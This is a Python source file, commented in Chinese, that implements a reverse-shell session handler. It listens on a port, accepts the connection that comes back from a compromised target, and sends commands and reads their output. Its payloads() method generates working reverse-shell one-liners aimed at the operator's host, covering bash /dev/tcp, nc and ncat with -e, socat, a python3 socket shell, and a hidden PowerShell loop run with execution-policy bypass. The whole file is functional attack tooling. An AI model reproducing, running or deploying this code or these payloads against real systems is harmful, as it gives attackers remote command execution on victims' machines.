"""单个反弹 shell 会话。

一个会话对应“一个监听端口 + 一条来自目标的连接”。
生命周期：`start_listener()` 开始监听 -> 目标反向连接建立会话 -> 可读写 -> `close()` 关闭。
"""
from __future__ import annotations

import socket
import threading
import time
from typing import Callable, Optional

# 连接断开后的回调签名：DisconnectCallback(session)
DisconnectCallback = Callable[["ReverseShellSession"], None]


class ReverseShellSession:
    def __init__(
        self,
        session_id: str,
        listen_host: str,
        port: int,
        advertise_host: str,
    ) -> None:
        self.id = session_id
        self.listen_host = listen_host  # 监听绑定的地址（一般 0.0.0.0）
        self.advertise_host = advertise_host  # 对外公布的 IP，目标据此连接
        self.port = port
        self.created_at = time.time()

        # 连接状态（会被多线程访问，读时注意加锁）
        self.connected: bool = False
        self.client_ip: Optional[str] = None
        self.connected_at: Optional[float] = None

        self._listener: Optional[socket.socket] = None
        self._conn: Optional[socket.socket] = None
        self._closed = False

        self._lock = threading.Lock()
        self._send_lock = threading.Lock()
        self._buffer = bytearray()
        self._buffer_lock = threading.Lock()
        self._data_event = threading.Event()
        self._disconnect_cb: Optional[DisconnectCallback] = None

    # ---------------------------------------------------------------- 生命周期
    def start_listener(self) -> None:
        """在 `self.port` 上开始监听，并启动接受线程。"""
        self._listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._listener.bind((self.listen_host, self.port))
        self._listener.listen(5)
        self._listener.settimeout(1.0)  # 1s 超时，便于检查是否已关闭
        threading.Thread(
            target=self._accept_loop, name=f"accept-{self.id}", daemon=True
        ).start()

    def _accept_loop(self) -> None:
        """接受目标的反向连接。

        监听端口在整个会话生命周期内保持开放，因此目标断开后可以重新连接到
        同一个端口。新连接到来时直接取代旧连接（“最新连接优先”），这样即使
        TCP 处于半开状态、旧的 recv 尚未感知到断开，重连也能立刻生效。
        """
        while not self._closed:
            try:
                conn, addr = self._listener.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            with self._lock:
                old = self._conn
                self._conn = conn
                self.connected = True
                self.client_ip = addr[0]
                self.connected_at = time.time()
            with self._buffer_lock:
                self._buffer.clear()  # 新连接用全新的输出缓冲
            self._data_event.clear()
            if old is not None:
                try:
                    old.close()
                except OSError:
                    pass
            self._start_reader(conn)
        # 会话关闭后关闭监听端口
        try:
            self._listener.close()
        except OSError:
            pass

    def _start_reader(self, conn: socket.socket) -> None:
        """为一条连接启动读取线程。

        每个 reader 线程绑定到它自己的 `conn`；一旦该连接被新连接取代或会话
        关闭，线程会自行结束，不会误操作新连接。
        """

        def reader() -> None:
            conn.settimeout(1.0)  # 定期醒来检查会话状态，避免永久阻塞
            while True:
                with self._lock:
                    if self._closed or conn is not self._conn or not self.connected:
                        break
                try:
                    data = conn.recv(4096)
                except socket.timeout:
                    continue
                except OSError:
                    break
                if not data:
                    break
                with self._buffer_lock:
                    # 防止连接被替换后，旧连接的残留数据混入新缓冲
                    if conn is self._conn:
                        self._buffer += data
                        self._data_event.set()
            # 只有当自己仍是当前连接时，才标记会话断开
            with self._lock:
                is_current = conn is self._conn and self.connected and not self._closed
            if is_current:
                self._mark_disconnected()

        threading.Thread(target=reader, name=f"reader-{self.id}", daemon=True).start()

    def _mark_disconnected(self) -> None:
        with self._lock:
            if not self.connected:
                return
            self.connected = False
        try:
            if self._conn:
                self._conn.close()
        except OSError:
            pass
        if self._disconnect_cb:
            self._disconnect_cb(self)

    def close(self) -> None:
        """关闭会话：关闭连接与监听端口，释放端口。"""
        with self._lock:
            self._closed = True
            self.connected = False
        for sock in (self._conn, self._listener):
            try:
                if sock:
                    sock.close()
            except OSError:
                pass
        self._data_event.set()

    # ---------------------------------------------------------------- 交互
    def send(self, data: bytes) -> None:
        """向目标发送原始字节。未连接时抛出 ConnectionError。"""
        with self._lock:
            conn = self._conn if self.connected else None
        if conn is None:
            raise ConnectionError("会话未连接")
        with self._send_lock:
            conn.sendall(data)

    def send_command(self, cmd: str) -> None:
        """发送一条命令（自动追加换行）。"""
        self.send(cmd.encode() + b"\n")

    def read_available(self, timeout: float = 0.2) -> bytes:
        """读取当前可用的输出。

        有数据则立即返回；否则最多等待 `timeout` 秒。返回后缓冲区被清空，
        因此返回的字节就是“这段时间内新到达的输出”。
        """
        with self._buffer_lock:
            if self._buffer:
                data = bytes(self._buffer)
                self._buffer.clear()
                return data
        self._data_event.wait(timeout)
        self._data_event.clear()
        with self._buffer_lock:
            data = bytes(self._buffer)
            self._buffer.clear()
        return data

    # ---------------------------------------------------------------- 序列化
    def payloads(self) -> dict:
        """生成多种反弹命令。

        注意：`/dev/tcp` 是 bash 特性，在 zsh / sh 等其它 shell 下会报
        “no such file or directory”。因此 `bash-c`（用 bash 显式包裹）
        才是跨 shell 兼容的默认项。
        """
        ip, port = self.advertise_host, self.port
        python = (
            "python3 -c 'import socket,subprocess,os;"
            "s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);"
            f's.connect(("{ip}",{port}));'
            "os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
            'subprocess.call(["/bin/sh","-i"])'
            "'"
        )
        powershell = (
            f"powershell -NoP -NonI -W Hidden -Exec Bypass -Command "
            f'"$c=New-Object System.Net.Sockets.TCPClient(\'{ip}\',{port});'
            f'$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};'
            f'while(($i=$s.Read($b,0,$b.Length)) -ne 0){{;'
            f'$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);'
            f'$sb=(iex $d 2>&1 | Out-String );'
            f'$b2=$sb+\'PS \'+(pwd).Path+\'> \';'
            f'$sbt=([text.encoding]::ASCII).GetBytes($b2);'
            f'$s.Write($sbt,0,$sbt.Length);$s.Flush()}};$c.Close()"'
        )
        return {
            "bash-c": f"bash -c 'bash -i >& /dev/tcp/{ip}/{port} 0>&1'",
            "bash": f"bash -i >& /dev/tcp/{ip}/{port} 0>&1",
            "zsh": f"nc {ip} {port} -e /bin/bash",
            "ncat": f"ncat {ip} {port} -e /bin/bash",
            "socat": f"socat TCP:{ip}:{port} EXEC:/bin/bash,pty,stderr,setsid,sigint,sane",
            "python3": python,
            "powershell": powershell,
        }

    def connect_command(self) -> str:
        """默认反弹命令（跨 shell 兼容的 bash -c 版）。"""
        return self.payloads()["bash-c"]

    def to_dict(self) -> dict:
        data = {
            "id": self.id,
            "ip": self.advertise_host,
            "port": self.port,
            "endpoint": f"{self.advertise_host}:{self.port}",
            "connected": self.connected,
            "client_ip": self.client_ip,
            "created_at": self.created_at,
            "connected_at": self.connected_at,
            "connect_command": self.connect_command(),
        }
        data["payloads"] = self.payloads()
        return data
